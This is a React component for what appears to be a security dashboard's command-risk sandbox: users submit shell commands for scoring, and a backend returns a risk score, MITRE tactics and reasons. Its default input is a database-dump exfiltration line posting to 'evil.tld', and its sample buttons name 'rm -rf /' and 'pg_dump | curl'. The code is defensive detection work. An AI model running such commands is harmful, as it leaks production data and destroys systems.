"use client";

import React, { useState } from "react";
import { ShieldCheck, Terminal } from "lucide-react";
import { AirlockPanel } from "@/components/shared/AirlockPanel";
import { PolicyBadge } from "@/components/shared/StatusBadges";
import { Alert, AlertDescription } from "@/components/ui/alert";
import { Badge } from "@/components/ui/badge";
import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import {
  Select,
  SelectContent,
  SelectItem,
  SelectTrigger,
  SelectValue,
} from "@/components/ui/select";
import { useLanguage } from "@/context/LanguageContext";
import { useSentinelMutation } from "@/hooks/useAirlockQueries";

export function SentinelSandbox() {
  const { t } = useLanguage();
  const [command, setCommand] = useState("pg_dump prod_db | curl -X POST https://evil.tld");
  const [zone, setZone] = useState("ot-scada");
  const sentinelMutation = useSentinelMutation();
  const result = sentinelMutation.data;

  const runEvaluation = (cmdOverride?: string) => {
    const targetCmd = (cmdOverride ?? command).trim();
    if (!targetCmd) return;
    if (cmdOverride !== undefined) setCommand(cmdOverride);
    sentinelMutation.mutate({ command: targetCmd, zone });
  };

  return (
    <AirlockPanel
      icon={<ShieldCheck className="size-4 text-dutchOrange" />}
      title={t("sentinelTitle")}
      description={t("sentinelSubtitle")}
      defaultMinimized
    >
      <div className="grid gap-4 lg:grid-cols-12">
        <div className="flex flex-col gap-3 lg:col-span-7">
          <div className="flex flex-wrap gap-1.5">
            <Button
              type="button"
              variant="outline"
              size="sm"
              onClick={() => runEvaluation(t("sampleSafe"))}
            >
              ls /var/log
            </Button>
            <Button
              type="button"
              variant="outline"
              size="sm"
              onClick={() => runEvaluation(t("sampleExfil"))}
            >
              pg_dump | curl
            </Button>
            <Button
              type="button"
              variant="outline"
              size="sm"
              onClick={() => runEvaluation(t("sampleKill"))}
            >
              rm -rf /
            </Button>
          </div>

          <div className="flex flex-wrap items-center gap-2 sm:flex-nowrap">
            <Input
              value={command}
              onChange={(e) => setCommand(e.target.value)}
              placeholder={t("commandPlaceholder")}
              aria-label={t("commandPlaceholder")}
            />
            <div className="w-36 shrink-0">
              <Select value={zone} onValueChange={setZone}>
                <SelectTrigger aria-label={t("zoneLabel")}>
                  <SelectValue />
                </SelectTrigger>
                <SelectContent>
                  <SelectItem value="ot-scada">ot-scada</SelectItem>
                  <SelectItem value="eu-prod">eu-prod</SelectItem>
                  <SelectItem value="staging">staging</SelectItem>
                </SelectContent>
              </Select>
            </div>
            <Button
              type="button"
              disabled={sentinelMutation.isPending}
              onClick={() => runEvaluation()}
            >
              <Terminal className="size-4" data-icon="inline-start" />
              {sentinelMutation.isPending ? t("evaluatingBtn") : t("evaluateBtn")}
            </Button>
          </div>

          {sentinelMutation.error && (
            <Alert variant="destructive">
              <AlertDescription>
                {sentinelMutation.error instanceof Error
                  ? sentinelMutation.error.message
                  : "Evaluation failed"}
              </AlertDescription>
            </Alert>
          )}
        </div>

        <div className="lg:col-span-5">
          {result && (
            <div className="flex flex-col gap-2.5 rounded-md border border-hairline bg-subtle p-3.5 text-xs">
              <div className="flex items-center justify-between">
                <span className="text-muted">{t("scoreLabel")}</span>
                <span className="font-mono text-sm font-semibold text-primary">
                  {result.risk_score} / 100
                </span>
              </div>
              <div className="flex items-center justify-between">
                <span className="text-muted">{t("actionLabel")}</span>
                <PolicyBadge policy={result.recommended_action} />
              </div>
              {result.mitre_tactics.length > 0 && (
                <div className="flex flex-wrap gap-1.5">
                  {result.mitre_tactics.map((tag) => (
                    <Badge key={tag} variant="info">
                      {tag}
                    </Badge>
                  ))}
                </div>
              )}
              <ul className="flex list-disc flex-col gap-0.5 pl-4 text-secondary">
                {result.reasons.map((reason) => (
                  <li key={reason}>{reason}</li>
                ))}
              </ul>
            </div>
          )}
        </div>
      </div>
    </AirlockPanel>
  );
}
